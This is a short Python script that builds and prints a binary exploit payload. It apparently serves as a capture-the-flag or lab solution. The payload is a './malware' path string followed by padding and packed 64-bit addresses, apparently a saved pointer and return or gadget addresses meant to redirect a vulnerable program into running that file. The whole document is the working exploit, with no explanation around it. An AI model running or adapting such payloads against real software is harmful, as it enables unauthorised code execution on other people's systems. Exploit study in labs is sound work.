import sys
import struct
p64 = lambda x: struct.pack("<Q", x)
payload  = b"./malware\x00"
payload += b"A" * 6
payload += p64(0x721000800fe8)
payload += p64(0x401a6b)
payload += p64(0x401c1f)

sys.stdout.buffer.write(payload)